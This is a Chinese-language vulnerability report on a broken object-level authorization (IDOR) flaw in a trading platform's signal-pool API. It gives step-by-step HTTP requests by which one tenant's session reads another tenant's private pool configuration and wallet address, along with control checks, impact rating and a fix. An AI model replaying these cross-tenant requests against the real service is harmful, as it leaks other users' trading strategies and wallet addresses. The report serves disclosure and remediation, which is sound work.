# traders.alpix.io — GET /api/v2.1/signal-pools/{pool_id} 对象级授权缺失（BOLA/IDOR）

## 结论
认证后无归属校验：任意非管理员租户可读取他人 `is_global=false` 信号池的完整配置与归属钱包地址。
集合端点按租户正确过滤 ⇒ 这是对象级 handler 校验遗漏，不是"数据本来就公开"。

## 前置
- 两个可 SIWE 自注册的钱包会话（`alpix_session` Cookie，`whoami` 里 `is_admin=false`），A=攻击者、B=受害租户
- B 已创建至少一个私有信号池（`is_global=false`，UUID `pool_id`）
- 只读，无需管理员；直连（`curl --noproxy '*'` / `requests(trust_env=False)`）

## 复现

### 1) B 建池，取 pool_id 与 B 的钱包地址
```http
POST /api/v2.1/signal-pools HTTP/2
Host: traders.alpix.io
Cookie: alpix_session=<B_SESSION>
Content-Type: application/json

{"name":"bola-test-B","enabled":false,"trigger":{"kind":"manual_only"},"strategy_ids":["preset-btc-only-solo-claude"],"symbols":["PERP_BTC_USDC"],"cooldown_seconds":60,"max_envelopes_per_minute":1}
```
→ `HTTP/2 201`，返回 `pool_id`（如 `41d9b79a-...`）与 `created_by_address=<B 钱包>`

### 2) B 自查基线
```http
GET /api/v2.1/signal-pools/<POOL_ID> HTTP/2
Host: traders.alpix.io
Cookie: alpix_session=<B_SESSION>
```
→ `200`，约 485B：
```json
{"pool_id":"<POOL_ID>","name":"bola-test-B","enabled":false,"is_global":false,
 "trigger":{"kind":"manual_only"},"strategy_ids":["preset-btc-only-solo-claude"],
 "symbols":["PERP_BTC_USDC"],"cooldown_seconds":60,"max_envelopes_per_minute":1,
 "created_at":"...","updated_at":"...",
 "created_by_address":"<B 钱包>","updated_by_address":"<B 钱包>"}
```

### 3) A 跨租户读取同一对象（攻击面）
```http
GET /api/v2.1/signal-pools/<POOL_ID> HTTP/2
Host: traders.alpix.io
Cookie: alpix_session=<A_SESSION>
```
→ `200`，485B，**与步骤 2 逐字节一致**（双向复测两次均成立），含 B 的 `created_by_address`

### 4) 对照（缺一不能定性）
| 请求 | 预期 | 说明 |
|---|---|---|
| 同 URL，无 Cookie | `401 {"detail":"Authentication required (no_session_cookie)"}` | 路由需认证，问题在认证后的归属校验 |
| 同会话，随机 UUID | `404 {"detail":"Signal pool '<uuid>' not found"}` | 200 源于对象真实存在，非路由恒回数据 |
| `GET /api/v2.1/signal-pools`（A 会话） | 仅 A 自己的池，total=1 | 集合端点按租户过滤 ⇒ 对象级 GET 属遗漏 |
| `GET /api/v2.1/signal-pools`（B 会话） | 仅 B 自己的池 | 同上 |
| `?tenant_id=<B>` / `?is_global=true` | 参数被忽略 | 不能靠 query 参数越权 |

## 判据（三条同时满足才算实锤）
1. 受害对象 `is_global=false` 且 `created_by_address` 属他人；
2. 攻击者会话对同一 URL 返回 200 且响应体与受害者自查一致（字段级对上，尤其 `created_by_address`）；
3. 认证缺失 → 401、随机主键 → 404、集合端点 → 按租户隔离，排除"公开数据/路由恒返回/无需认证"三种解释。

## 常见失败原因
- 没带 Cookie（或 Cookie 属于别的域名/已过期）→ 401
- 用管理员会话验证：无法区分"管理员豁免"与"归属校验缺失"，必须两个 `is_admin=false` 租户
- 拿到的 pool_id 是 `is_global=true` 的公共池 → 本应对所有人可见，不算越权
- 本地 HTTP 代理劫持 → 代理页/TLS 重置，误判接口不存在；加 `--noproxy '*'`

## 影响
泄露：他人交易策略参数（trigger/strategy_ids/symbols/节流配置）+ 池归属钱包地址 + 时间戳。
属侦察/隐私泄漏与租户隔离破坏，不含资金、持仓、审计数据 → medium。
不可直接造成资金损失；pool_id 为 UUID，需要先行泄露（分享链接、前端日志、协作场景）才能定向读取。

## 修复方向
在 handler 内按 `tenant_id`/`created_by` 过滤：`WHERE pool_id=? AND (tenant_id=? OR is_global=true)`，并在 404/403 上保持与集合端点一致的语义。
